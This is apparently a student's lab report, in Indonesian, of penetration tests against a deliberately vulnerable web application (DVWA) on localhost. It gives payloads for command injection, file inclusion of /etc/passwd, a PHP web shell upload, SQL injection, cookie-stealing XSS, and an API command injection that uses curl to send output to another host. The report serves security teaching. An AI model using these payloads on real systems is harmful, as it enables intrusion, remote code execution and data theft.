# PRAKTIK PENETRATION TESTING DVWA (LOCALHOST)

# 

<img src="./gambar_tugas_ksi/media/image1.png"
style="width:1.475in;height:1.49097in" />

**PROGRAM STUDI SISTEM INFORMASI**

**FAKULTAS TEKNIK DAN INFORMATIKA**

**2026**

**Profil TIM Proyek Akhir**

|                   |          |
|:-----------------:|:--------:|
|     **Nama**      | **NIM**  |
| Mohammad Adam Nur | 19230359 |

# PRAKTIK PENETRATION TESTING DVWA (LOCALHOST)

## Minggu ke-3 (Praktik 1) : Install dan Setup DVWA

<table>
<colgroup>
<col style="width: 16%" />
<col style="width: 49%" />
<col style="width: 33%" />
</colgroup>
<tbody>
<tr>
<td style="text-align: center;">Test Name</td>
<td style="text-align: center;">Test Case</td>
<td style="text-align: center;">Result</td>
</tr>
<tr>
<td style="text-align: center;">DVWA Installation</td>
<td style="text-align: center;">Install dvwa dan mariadb server dengan
docker</td>
<td style="text-align: center;"> <img
src="./gambar_tugas_ksi/media/image2.png"
style="width:2.91667in;height:0.81944in" /></td>
</tr>
<tr>
<td style="text-align: center;">Database Setup</td>
<td style="text-align: center;">Akses halaman awal DVWA “/setup.php”
lalu klik tombol Create / Reset Database</td>
<td style="text-align: center;"> <img
src="./gambar_tugas_ksi/media/image3.png"
style="width:6.86458in;height:1.64583in" /></td>
</tr>
<tr>
<td style="text-align: center;">Login Default</td>
<td style="text-align: center;"> Login username = admin; password =
password</td>
<td style="text-align: center;"><p> <img
src="./gambar_tugas_ksi/media/image4.png"
style="width:2.89167in;height:2.34444in" /></p>
<p><img src="./gambar_tugas_ksi/media/image5.png"
style="width:2.88264in;height:2.3125in" /></p></td>
</tr>
<tr>
<td style="text-align: center;">Security Level</td>
<td style="text-align: center;">Merubah security level dari default
Impossible ke Low</td>
<td style="text-align: center;"> <img
src="./gambar_tugas_ksi/media/image6.png"
style="width:5.41806in;height:1.76389in" /></td>
</tr>
</tbody>
</table>

## Minggu ke-5 (Praktik 2): Brute Force, Command Injection, CSRF

|  |  |  |
|:--:|:--:|:--:|
| Test Name | Test Case | Result |
| Brute Force - Low |  Tidak ada proteksi dan pembatasan sama sekali (rate limiting). |  <img src="./gambar_tugas_ksi/media/image7.png"
style="width:3.48958in;height:1.73611in" /> |
| Brute Force - Medium |  Menggunakan fungsi sleep() dan pengamanan metode pengiriman data. |  <img src="./gambar_tugas_ksi/media/image8.png"
style="width:3.48958in;height:1.72222in" /> |
| Brute Force - High |  Menggunakan Anti-CSRF Token dan proteksi sesi. |  <img src="./gambar_tugas_ksi/media/image9.png"
style="width:3.48958in;height:1.72222in" /> |

## Minggu ke-5 (Praktik 2): Command Injection

<table>
<colgroup>
<col style="width: 28%" />
<col style="width: 31%" />
<col style="width: 40%" />
</colgroup>
<tbody>
<tr>
<td style="text-align: center;">Test Name</td>
<td style="text-align: center;">Test Case</td>
<td style="text-align: center;">Result</td>
</tr>
<tr>
<td style="text-align: center;">Command Injection - Low</td>
<td style="text-align: left;"><p>Tambah command pwd (print work
directory) setelah double ampersand “&amp;&amp;” lalu tambah command ls
–a untuk melihat hidden file setelah command pipeline, server
menjalankan perintah tanpa ada filter command</p>
<p>Test case command:</p>
<p>127.0.0.1 &amp;&amp; pwd &amp;&amp; ls -a</p></td>
<td style="text-align: center;"> <img
src="./gambar_tugas_ksi/media/image10.png"
style="width:3.83403in;height:2.05278in" /></td>
</tr>
<tr>
<td style="text-align: center;">Command Injection - Medium</td>
<td style="text-align: left;"><p>Perintah tambahan selain `ping` akan
difilter dan diabaikan oleh server, server gagal menjalankan command
karena command yang sudah difilter invalid</p>
<p>Test case command:</p>
<p>`127.0.0.1 &amp;&amp; pwd &amp;&amp; ls -a`</p>
<p>server melakukan filter, command menjadi</p>
<p>`127.0.0.1 ls –a` (yang mana command ini valid dan server gagal
menjalankan command) namun masih bisa dibypass dengan operator lain
seperti pipeline “|” karena tidak masuk ke dalam operator yang
diblacklist</p>
<p>Test case command 2:</p>
<p>127.0.0.1 | ls -a</p></td>
<td style="text-align: center;"> <img
src="./gambar_tugas_ksi/media/image11.png"
style="width:4.13542in;height:1.23194in" /></td>
</tr>
<tr>
<td style="text-align: center;">Command Injection - High</td>
<td style="text-align: left;"><p>Operator seperti pipeline ‘|’, pipe
“||”, ampersand “&amp;” dan lainnya sudah masuk ke dalam blacklist di
server, sehingga server akan melakukan filter dan membuat command
menjadi invalid</p>
<p>Test command:</p>
<p>127.0.0.1 | ls –a</p></td>
<td style="text-align: center;"><p> <img
src="./gambar_tugas_ksi/media/image12.png"
style="width:3.67917in;height:0.59028in" /></p>
<p><img src="./gambar_tugas_ksi/media/image13.png"
style="width:2.64583in;height:2.6in" /></p></td>
</tr>
</tbody>
</table>

## Minggu ke-5 (Praktik 2): CSRF 

|  |  |  |
|:--:|:--:|:--:|
| Test Name | Test Case | Result |
| CSRF - Low | Mengubah password langsung tidak ada validasi atau proteksi sama sekali terhadap permintaan yang masuk. |  <img src="./gambar_tugas_ksi/media/image14.png"
style="width:3.48958in;height:1.84722in" /> |
| CSRF - Medium |  Mengubah password langsung dengan validasi menggunakan pengecekan header HTTP_REFERER. |  <img src="./gambar_tugas_ksi/media/image15.png"
style="width:3.48958in;height:1.72222in" /> |
| CSRF - High |  Menggunakan **Anti-CSRF Token.** |  <img src="./gambar_tugas_ksi/media/image16.png"
style="width:3.48958in;height:1.73611in" /> |

## 

## Minggu ke-6 (Praktik 3) : File Inclusion, File Upload, Insecure CAPTCHA

|  |  |  |
|:--:|:--:|:--:|
| Test Name | Test Case | Result |
| LFI - Low | http://localhost/vulnerabilities/fi/?page=../../../../../../etc/passwd |  <img src="./gambar_tugas_ksi/media/image17.png"
style="width:3.48958in;height:1.75in" /> |
| LFI - Medium |  http://localhost/vulnerabilities/fi/?page=..././..././..././..././etc/passwd |  <img src="./gambar_tugas_ksi/media/image18.png"
style="width:3.48958in;height:1.73611in" /> |
| LFI - High | http://localhost/vulnerabilities/fi/?page=file:///etc/passwd |  <img src="./gambar_tugas_ksi/media/image19.png"
style="width:3.48958in;height:1.73611in" /> |

## Minggu ke-6 (Praktik 3): File Upload 

<table>
<colgroup>
<col style="width: 28%" />
<col style="width: 31%" />
<col style="width: 40%" />
</colgroup>
<tbody>
<tr>
<td style="text-align: center;">Test Name</td>
<td style="text-align: center;">Test Case</td>
<td style="text-align: center;">Result</td>
</tr>
<tr>
<td style="text-align: center;">File Upload - Low</td>
<td style="text-align: left;"><p>Mengunggah script PHP (shell.php) ,
lalu mengakses <em>path</em> file tersebut di browser untuk menjalankan
<em>Remote Code Execution</em></p>
<p>Isi shell.php</p>
<p>`&lt;?php system($_GET['cmd']); ?&gt;`</p>
<p>Lalu akses file tersebut di path
`localhost:4280/hackable/uploads/shell.php?cmd=whoami`</p></td>
<td style="text-align: center;"><p> <img
src="./gambar_tugas_ksi/media/image20.png"
style="width:3.48958in;height:1.50764in" /></p>
<p><img src="./gambar_tugas_ksi/media/image21.png"
style="width:4.47431in;height:1.51528in" /></p></td>
</tr>
<tr>
<td style="text-align: center;">File Upload - Medium</td>
<td style="text-align: left;">Bypass validasi <em>MIME Type</em> dengan
menggunakan Browser Developer Tools untuk memanipulasi <em>header</em>
HTTP dari `application/x-php’ menjadi `image/jpeg` saat proses
<em>upload</em> `shell.php`</td>
<td style="text-align: center;"><p> <img
src="./gambar_tugas_ksi/media/image22.png"
style="width:2.6875in;height:0.3125in" /></p>
<p><img src="./gambar_tugas_ksi/media/image23.png"
style="width:4.6875in;height:0.76667in" /></p></td>
</tr>
<tr>
<td style="text-align: center;">File Upload - High</td>
<td style="text-align: left;"> Bypass fungsi `getimagesize()` dengan
menyuntikkan payload php ke dalam struktur file gambar asli. Lalu
eksekusi dilakukan dengan akses di file inclusion</td>
<td style="text-align: center;"> <img
src="./gambar_tugas_ksi/media/image23.png"
style="width:3.90694in;height:0.63889in" /></td>
</tr>
</tbody>
</table>

## Minggu ke-6 (Praktik 3): Insecure CAPTCHA

<table>
<colgroup>
<col style="width: 28%" />
<col style="width: 30%" />
<col style="width: 40%" />
</colgroup>
<tbody>
<tr>
<td style="text-align: center;">Test Name</td>
<td style="text-align: center;">Test Case</td>
<td style="text-align: center;">Result</td>
</tr>
<tr>
<td style="text-align: center;">CAPTCHA - Low</td>
<td style="text-align: left;">Memanipulasi alur logika aplikasi dengan
mencegat HTTP POST <em>request</em> menggunakan Element Inspector pada
browser (F12) dan mengubah parameter tersembunyi step=1 menjadi step=2
untuk melompati validasi CAPTCHA</td>
<td style="text-align: center;"><p><img
src="./gambar_tugas_ksi/media/image24.png"
style="width:3.36458in;height:0.67708in" /></p>
<p> <img src="./gambar_tugas_ksi/media/image25.png"
style="width:3.49306in;height:1.18264in" /></p></td>
</tr>
<tr>
<td style="text-align: center;">CAPTCHA - Medium</td>
<td style="text-align: left;">Bypass validasi tambahan dengan mencegat
<em>request</em> di Browser Developer Tools, mengubah parameter step=2,
dan menyuntikkan parameter buatan &amp;passed_captcha=true ke dalam HTTP
<em>request body</em></td>
<td style="text-align: center;"><p> <img
src="./gambar_tugas_ksi/media/image26.png"
style="width:3.55069in;height:0.30278in" /></p>
<p><img src="./gambar_tugas_ksi/media/image27.png"
style="width:3.40972in;height:1.07986in" /></p></td>
</tr>
<tr>
<td style="text-align: center;">CAPTCHA - High</td>
<td style="text-align: left;"> Memanfaatkan celah <em>logic flaw</em>
pada validasi <em>User-Agent</em>. Menggunakan fitur <em>Network
conditions</em> di <em>Developer Tools</em> untuk memalsukan
<em>User-Agent</em> menjadi reCAPTCHA, dikombinasikan dengan pengubahan
nilai parameter HTML step=1 menjadi step=2</td>
<td style="text-align: center;"><p> <img
src="./gambar_tugas_ksi/media/image28.png"
style="width:2.70833in;height:0.30208in" /></p>
<p><img src="./gambar_tugas_ksi/media/image29.png"
style="width:5.77986in;height:0.29653in" /></p>
<p><img src="./gambar_tugas_ksi/media/image30.png"
style="width:3.59931in;height:1.27292in" /></p></td>
</tr>
</tbody>
</table>

## Minggu ke-7 (Praktik 4): SQL Injection, Blind SQL Injection, Weak Session IDs

<table>
<colgroup>
<col style="width: 28%" />
<col style="width: 31%" />
<col style="width: 40%" />
</colgroup>
<tbody>
<tr>
<td style="text-align: center;">Test Name</td>
<td style="text-align: center;">Test Case</td>
<td style="text-align: center;">Result</td>
</tr>
<tr>
<td style="text-align: center;">SQL Injection - Low</td>
<td style="text-align: left;"><p>Memanipulasi query database secara
langsung melalui <em>input field</em> dengan menyuntikkan operator
logika <em>True</em> dan memanipulasi penutup <em>string</em></p>
<p>Payload: ‘ OR ‘1’=’1</p></td>
<td style="text-align: center;"> <img
src="./gambar_tugas_ksi/media/image31.png"
style="width:3.30208in;height:2.09583in" /></td>
</tr>
<tr>
<td style="text-align: center;">SQL Injection - Medium</td>
<td style="text-align: left;"><p> Bypass filter input dropdown (POST)
menggunakan Browser Developer Tools. Lalu memodifikasi atribut
`&lt;option value=”2”&gt;’ pada DOM HTML menjadi nilai logika True tanpa
menggunakan karakter kutip tunggal</p>
<p>Payload HTML:</p>
<p>‘&lt;option value=”2 OR 2=2”&gt;’</p></td>
<td style="text-align: center;"><p> <img
src="./gambar_tugas_ksi/media/image32.png"
style="width:2.61458in;height:0.23958in" /></p>
<p><img src="./gambar_tugas_ksi/media/image33.png"
style="width:3.46944in;height:2.17778in" /></p></td>
</tr>
<tr>
<td style="text-align: center;">SQL Injection - High</td>
<td style="text-align: left;"><p> Menyuntikkan payload melalui popup
window (Session Transfer) dan menggunakan karakter tagar (#) untuk
menjadikan sisa query interneal server (seperti perintah LIMIT 1)
sebagai comment (diabaikan oleh eksekutor database)</p>
<p>Payload:</p>
<p>‘ OR 3=3 #</p></td>
<td style="text-align: center;"><p> <img
src="./gambar_tugas_ksi/media/image34.png"
style="width:2.63542in;height:1.60417in" /></p>
<p><img src="./gambar_tugas_ksi/media/image35.png"
style="width:2.94583in;height:3.18819in" /></p></td>
</tr>
</tbody>
</table>

## Minggu ke-7 (Praktik 4): Blind SQL Injection

<table>
<colgroup>
<col style="width: 28%" />
<col style="width: 31%" />
<col style="width: 40%" />
</colgroup>
<tbody>
<tr>
<td style="text-align: center;">Test Name</td>
<td style="text-align: center;">Test Case</td>
<td style="text-align: center;">Result</td>
</tr>
<tr>
<td style="text-align: center;">Blind SQL Injection - Low</td>
<td style="text-align: left;"><p>Menyuntikkan fungsi penunda waktu
bawaan database MySQL (SLEEP) untuk membuktikan terjadinya eksekusi
perintah SQL di backend tanpa perlu melihat data</p>
<p>Payload: 1’ AND SLEEP(5) #</p></td>
<td style="text-align: center;"><p> <img
src="./gambar_tugas_ksi/media/image36.png"
style="width:2.90625in;height:0.44792in" /></p>
<p><img src="./gambar_tugas_ksi/media/image37.png"
style="width:3.25069in;height:1.02014in" /></p></td>
</tr>
<tr>
<td style="text-align: center;">Blind SQL Injection - Medium</td>
<td style="text-align: left;"><p> Bypass proteksi antarmuka (UI) berupa
dropdown menu dengan memodifikasi DOM HTML (F12) untuk menyisipkan
payload <em>Time-based</em> tanpa menggunakan tanda kutip</p>
<p>Payload HTML: ‘&lt;option value=”2 AND SLEEP(5)”&gt;</p></td>
<td style="text-align: center;"><p> <img
src="./gambar_tugas_ksi/media/image38.png"
style="width:3.02083in;height:0.25in" /></p>
<p><img src="./gambar_tugas_ksi/media/image39.png"
style="width:2.86458in;height:0.36458in" /></p>
<p><img src="./gambar_tugas_ksi/media/image40.png"
style="width:3.35486in;height:1.18958in" /></p></td>
</tr>
<tr>
<td style="text-align: center;">Blind SQL Injection - High</td>
<td style="text-align: left;"><p> Mengeksploitasi input berbasis
<em>Session</em> melalui jendela <em>popup</em> dan menggunakan karakter
komentar (#) untuk menghilangkan efek validasi LIMIT 1 dan query asli
server</p>
<p>Payload: 3’ AND SLEEP(5) #</p></td>
<td style="text-align: center;"><p> <img
src="./gambar_tugas_ksi/media/image41.png"
style="width:2.86458in;height:0.42708in" /></p>
<p><img src="./gambar_tugas_ksi/media/image42.png"
style="width:2.32292in;height:1.59375in" /></p>
<p><img src="./gambar_tugas_ksi/media/image43.png"
style="width:3.32847in;height:1.05069in" /></p></td>
</tr>
</tbody>
</table>

## Minggu ke-7 (Praktik 4): Weak Session IDs

<table>
<colgroup>
<col style="width: 28%" />
<col style="width: 31%" />
<col style="width: 40%" />
</colgroup>
<tbody>
<tr>
<td style="text-align: center;">Test Name</td>
<td style="text-align: center;">Test Case</td>
<td style="text-align: center;">Result</td>
</tr>
<tr>
<td style="text-align: center;">Weak Session - Low</td>
<td style="text-align: left;">Melakukan analisis pada format pembuatan
Session ID dengan melakukan request secara berulang dan memantau nilai
<em>cookie</em> ‘<em>dvwaSession</em>’ melalui tab
<em>Application/Storage</em> di Browser Developer Tools</td>
<td style="text-align: center;"><p> <img
src="./gambar_tugas_ksi/media/image44.png"
style="width:2.27083in;height:0.27083in" /></p>
<p><img src="./gambar_tugas_ksi/media/image45.png"
style="width:2.27083in;height:0.27083in" /></p></td>
</tr>
<tr>
<td style="text-align: center;">Weak Session - Medium</td>
<td style="text-align: left;">Melakukan inspeksi ‘<em>dvwaSession</em>’
yang dihasilkan, mengidentifikasinya sebagai <em>Unix Timestamp</em>
berbasis waktu eksekusi, lalu mengkonversinya untuk membuktikan bahwa
polanya dapat diprediksi</td>
<td style="text-align: center;"><p> <img
src="./gambar_tugas_ksi/media/image46.png"
style="width:3.44861in;height:0.22986in" /></p>
<p><img src="./gambar_tugas_ksi/media/image47.png"
style="width:2.45833in;height:3.19514in" /></p></td>
</tr>
<tr>
<td style="text-align: center;">Weak Session - High</td>
<td style="text-align: left;">Mengidentifikasi ‘dvwaSession’ sebagai
hash MD5 dan melakukan <em>decryption/cracking</em> menggunakan tools
online untuk mengungkap bahwa nilai aslinya tetaplah angka berurutan
yang disamarkan (<em>hashed sequential ID</em>)</td>
<td style="text-align: center;"><p> <img
src="./gambar_tugas_ksi/media/image48.png"
style="width:3.16667in;height:0.32083in" /></p>
<p><img src="./gambar_tugas_ksi/media/image49.png"
style="width:4.33403in;height:1.24028in" /></p></td>
</tr>
</tbody>
</table>

## Minggu ke-9 (Praktik 5): XSS (DOM), XSS (Stored)

## 

<table>
<colgroup>
<col style="width: 28%" />
<col style="width: 31%" />
<col style="width: 40%" />
</colgroup>
<tbody>
<tr>
<td style="text-align: center;">Test Name</td>
<td style="text-align: center;">Test Case</td>
<td style="text-align: center;">Result</td>
</tr>
<tr>
<td style="text-align: center;">DOM XSS - Low</td>
<td style="text-align: left;"><p>Menyuntikkan script alert javascript
“&lt;script&gt;alert(“Test XSS Low”)&lt;/script&gt;” ke dalam
parameter</p>
<p>?default=</p></td>
<td style="text-align: center;"><p><img
src="./gambar_tugas_ksi/media/image50.png"
style="width:3.50069in;height:0.14653in" /> </p>
<p><img src="./gambar_tugas_ksi/media/image51.png"
style="width:3.50069in;height:1.43194in" /></p></td>
</tr>
<tr>
<td style="text-align: center;">DOM XSS - Medium</td>
<td style="text-align: left;"><p>Menyuntikkan script menggunakan tag img
dan event onerror, sehingga payload XSS tetap dieksekusi </p>
<p>http://localhost:4280/vulnerabilities/xss_d/?default=English#%3Cimg%20src=x%20onerror=alert(%22Test%22)%3E</p></td>
<td style="text-align: center;"><img
src="./gambar_tugas_ksi/media/image52.png"
style="width:3.50069in;height:0.72083in" /> </td>
</tr>
<tr>
<td style="text-align: center;">DOM XSS - High</td>
<td
style="text-align: center;"><p>http://localhost:4280/vulnerabilities/xss_d/?default=English&amp;%3Cscript%3Ealert(document.cookie)%3C/script%3E</p>
<p>Script javascript:</p>
<p>default=English&amp;&lt;script&gt;alert(document.cookie)&lt;/script&gt;</p></td>
<td style="text-align: center;"><img
src="./gambar_tugas_ksi/media/image53.png"
style="width:3.50069in;height:0.77292in" /> </td>
</tr>
</tbody>
</table>

## Minggu ke-9 (Praktik 5): XSS (Stored)

<table>
<colgroup>
<col style="width: 28%" />
<col style="width: 31%" />
<col style="width: 40%" />
</colgroup>
<tbody>
<tr>
<td style="text-align: center;">Test Name</td>
<td style="text-align: center;">Test Case</td>
<td style="text-align: center;">Result</td>
</tr>
<tr>
<td style="text-align: center;">Stored XSS - Low</td>
<td style="text-align: left;"><p>Form message:</p>
<p>&lt;script&gt;alert(“Halo Kebobolan”)&lt;/script&gt;</p></td>
<td style="text-align: center;"><img
src="./gambar_tugas_ksi/media/image55.png"
style="width:3.50069in;height:0.85556in" /> </td>
</tr>
<tr>
<td style="text-align: center;">Stored XSS - Medium</td>
<td style="text-align: left;"><p>Form name diisi dengan payload selain
tag script</p>
<p>&lt;img src=x onerror=alert(Test)&gt;</p>
<p>Lalu maxlength pada input diubah nilainya &gt;10. Pada test case ini
diubah menjadi 50</p></td>
<td style="text-align: center;"><img
src="./gambar_tugas_ksi/media/image56.png"
style="width:3.50069in;height:0.85556in" /> </td>
</tr>
<tr>
<td style="text-align: center;">Stored XSS - High</td>
<td style="text-align: left;"><p>Form name diisi dengan payload selain
tag script</p>
<p>&lt;img src=x onerror=alert(Test)&gt;</p>
<p>Karena pada level high hanya menghilangkan pattern “&lt;s*c*r*i*p*t".
Yang mana masih bisa di-bypass menggunakan events lain seperti onload,
onerror dan lainnya</p></td>
<td style="text-align: center;"><img
src="./gambar_tugas_ksi/media/image56.png"
style="width:3.50069in;height:0.85556in" /> </td>
</tr>
</tbody>
</table>

## Minggu ke-10 (Praktik 6): CSP Bypass, JavaScript Attacks, Open HTTP Redirect

<table>
<colgroup>
<col style="width: 28%" />
<col style="width: 31%" />
<col style="width: 40%" />
</colgroup>
<tbody>
<tr>
<td style="text-align: center;">Test Name</td>
<td style="text-align: center;">Test Case</td>
<td style="text-align: center;">Result</td>
</tr>
<tr>
<td style="text-align: center;">CSP Bypass - Low</td>
<td
style="text-align: center;">https://cdn.jsdelivr.net/gh/digininja/csp_bypass/alert.js</td>
<td style="text-align: center;"><img
src="./gambar_tugas_ksi/media/image58.png"
style="width:3.50069in;height:0.94722in" /> </td>
</tr>
<tr>
<td style="text-align: center;">CSP Bypass - Medium</td>
<td style="text-align: left;">&lt;script
nonce="TmV2ZXIgZ29pbmcgdG8gZ2l2ZSB5b3UgdXA="&gt;alert(“Test
123”)&lt;/script&gt;</td>
<td style="text-align: center;"><img
src="./gambar_tugas_ksi/media/image59.png"
style="width:3.50069in;height:0.86181in" /> </td>
</tr>
<tr>
<td style="text-align: center;">CSP Bypass - High</td>
<td style="text-align: left;"><p>Tambah baris kode di file jsonp.php</p>
<p>echo "alert(document.cookie);" . $callback . "(" . json_encode($outp)
. ")";</p></td>
<td style="text-align: center;"><img
src="./gambar_tugas_ksi/media/image60.png"
style="width:3.50069in;height:1.20417in" /> </td>
</tr>
</tbody>
</table>

## Minggu ke-10 (Praktik 6): Open HTTP Redirect

<table>
<colgroup>
<col style="width: 28%" />
<col style="width: 31%" />
<col style="width: 40%" />
</colgroup>
<tbody>
<tr>
<td style="text-align: center;"><img
src="./gambar_tugas_ksi/media/image61.png"
style="width:3.50069in;height:1.95in" />Test Name</td>
<td style="text-align: center;">Test Case</td>
<td style="text-align: center;">Result</td>
</tr>
<tr>
<td style="text-align: center;">JavaScript Attack - Low</td>
<td style="text-align: left;">Rubah phrase menjadi “success” dan sebelum
submit, masuk ke devtools → console lalu jalankan function
generate_token(); </td>
<td style="text-align: center;"><img
src="./gambar_tugas_ksi/media/image62.png"
style="width:2.04167in;height:1.04167in" /> </td>
</tr>
<tr>
<td style="text-align: center;">Open Redirect - Low</td>
<td
style="text-align: left;">http://localhost:4280/vulnerabilities/open_redirect/source/low.php?redirect=https://digi.ninja</td>
<td style="text-align: center;"><p> Web langsung redirect ke halaman
yang dituju</p>
<p><img src="./gambar_tugas_ksi/media/image63.png"
style="width:3.50069in;height:2.08333in" /></p></td>
</tr>
<tr>
<td style="text-align: center;">Open Redirect - High</td>
<td
style="text-align: left;">http://localhost:4280/vulnerabilities/open_redirect/source/low.php?redirect=https://digi.ninja/?a=info.php</td>
<td style="text-align: left;"><p>Langsung diarahkan ke web yang dituju
namun harus menambahkan parameter baru “?a=info.php” supaya tidak
dilempar ke halaman info.php</p>
<p><img src="./gambar_tugas_ksi/media/image63.png"
style="width:3.50069in;height:2.08333in" /></p></td>
</tr>
</tbody>
</table>

## Minggu ke-11 (Praktik 7): Authorisation Bypass, Cryptography, Keamanan API

<table>
<colgroup>
<col style="width: 32%" />
<col style="width: 29%" />
<col style="width: 37%" />
</colgroup>
<tbody>
<tr>
<td style="text-align: center;">Test Name</td>
<td style="text-align: center;">Test Case</td>
<td style="text-align: center;">Result</td>
</tr>
<tr>
<td style="text-align: center;">Authorisation Bypass - Low</td>
<td style="text-align: left;">Login dengan user: gordonb dan password:
abc123 lalu akses ke halaman
http://localhost:4280/vulnerabilities/authbypass/</td>
<td style="text-align: left;">User bisa mengakses halaman tersebut tanpa
adanya validasi role admin, semua user termasuk admin dan user biasa
bisa mengakses halaman update user tersebut</td>
</tr>
<tr>
<td style="text-align: center;">Authorisation Bypass - Medium</td>
<td style="text-align: left;">Login dengan user: gordonb dan password:
abc123 lalu akses ke halaman
http://localhost:4280/vulnerabilities/authbypass/get_user_data.php</td>
<td style="text-align: left;">Halaman html tidak bisa diakses namun
hanya menampilkan data user dalam bentuk teks</td>
</tr>
<tr>
<td style="text-align: center;">Authorisation Bypass - High</td>
<td style="text-align: center;"><p>Login dengan user: gordonb dan
password: abc123 lalu akses ke halaman <a
href="http://localhost:4280/vulnerabilities/authbypass/get_user_data.php">http://localhost:4280/vulnerabilities/authbypass/get_user_data.php</a></p>
<p>Masuk ke console dan masukkan script untuk bypass method POST</p>
<p>fetch('change_user_details.php', {</p>
<p>method: 'POST',</p>
<p>headers: {</p>
<p>'Accept': 'application/json',</p>
<p>'Content-Type': 'application/json'</p>
<p>},</p>
<p>body: JSON.stringify({ 'id':1, "first_name": "Haru", "surname":
"Urara" })</p>
<p>}</p>
<p>)</p>
<p>.then((response) =&gt; response.json())</p>
<p>.then((data) =&gt; console.log(data));</p></td>
<td style="text-align: center;">User dengan id 1 data first_name dan
surname berubah </td>
</tr>
</tbody>
</table>

## Minggu ke-11 (Praktik 7): Cryptography

<table>
<colgroup>
<col style="width: 32%" />
<col style="width: 29%" />
<col style="width: 37%" />
</colgroup>
<tbody>
<tr>
<td style="text-align: center;">Test Name</td>
<td style="text-align: center;">Test Case</td>
<td style="text-align: center;">Result</td>
</tr>
<tr>
<td style="text-align: center;">Cryptography - Low</td>
<td
style="text-align: center;"><p>=Lg4WGlQZChhSFBYSEB8bBQtPGxdNQSwEHREOAQY=</p>
<p>Encode menggunakan base64</p></td>
<td style="text-align: center;"><img
src="./gambar_tugas_ksi/media/image64.png"
style="width:2.36806in;height:1.96111in" /> </td>
</tr>
<tr>
<td style="text-align: center;">Cryptography - Medium</td>
<td
style="text-align: left;"><p>3061837c4f9debaf19d4539bfa0074c1174d4b2659239bbc50646e14a70becef837d1e6b16bfae07b776feb7afe57630caeb574f10f349ed839fbfd223903368873580b2e3e494ace1e9e8035f0e7e07</p>
<p>Memanipulasi beberapa token yang ada. Ambil token user Sweep sebagai
token utama lalu dibagi 32 karakter, setelah itu lakukan hal yang sama
dengan token user lain lalu manipulasi token user sweep dengan token
user yang lain</p></td>
<td style="text-align: center;"><img
src="./gambar_tugas_ksi/media/image66.png"
style="width:3.28819in;height:0.68611in" /> </td>
</tr>
<tr>
<td style="text-align: center;">Cryptography - High</td>
<td
style="text-align: center;">{"token":"PhQwGVA3q+T2mT+L3Pe5Vg==","iv":"MTIzNDU2NzsxMjM0NTY3OA=="}</td>
<td style="text-align: center;"><img
src="./gambar_tugas_ksi/media/image69.png"
style="width:3.28819in;height:1.63611in" /> </td>
</tr>
</tbody>
</table>

## Minggu ke-11 (Praktik 7): Keamanan API

<table>
<colgroup>
<col style="width: 28%" />
<col style="width: 31%" />
<col style="width: 40%" />
</colgroup>
<tbody>
<tr>
<td style="text-align: center;">Test Name</td>
<td style="text-align: center;">Test Case</td>
<td style="text-align: center;">Result</td>
</tr>
<tr>
<td style="text-align: center;">API Security - Low</td>
<td style="text-align: center;">curl
http://localhost:4280/vulnerabilities/api/v2/user/1</td>
<td style="text-align: center;"><p>{"id":1,"name":"tony","level":0}</p>
<p><img src="./gambar_tugas_ksi/media/image70.png"
style="width:3.50069in;height:0.26042in" /></p></td>
</tr>
<tr>
<td style="text-align: center;">API Security - Medium</td>
<td style="text-align: center;"><p>Intercept dengan Burp Suite lalu
tambahkan</p>
<p>{</p>
<p>"name":"morph",</p>
<p>"level":0</p>
<p>}</p>
<p> </p></td>
<td style="text-align: center;"><img
src="./gambar_tugas_ksi/media/image71.png"
style="width:3.50069in;height:1.46528in" /> </td>
</tr>
<tr>
<td style="text-align: center;">API Security - High</td>
<td style="text-align: center;"><p> Masuk ke repeater pada burp suite,
harus parsing apinya dengan ekstensi openapi parser, lalu pilih endpoint
/api/v2/health/connectivity lalu send to repeater dan masuk ke tab
repeater</p>
<p>sebelum masukkan script, klik kanan untuk change request method ke
POST lalu</p>
<p>masukkan</p>
<p>{"target":"localhost;curl
http://192.168.10.6:1111?Documents/test/cmd.php=$(whoami)"</p>
<p>}</p></td>
<td style="text-align: center;"><p><img
src="./gambar_tugas_ksi/media/image73.png"
style="width:3.50069in;height:0.58889in" /> </p>
<p><img src="./gambar_tugas_ksi/media/image74.png"
style="width:3.50069in;height:0.56875in" /></p></td>
</tr>
</tbody>
</table>
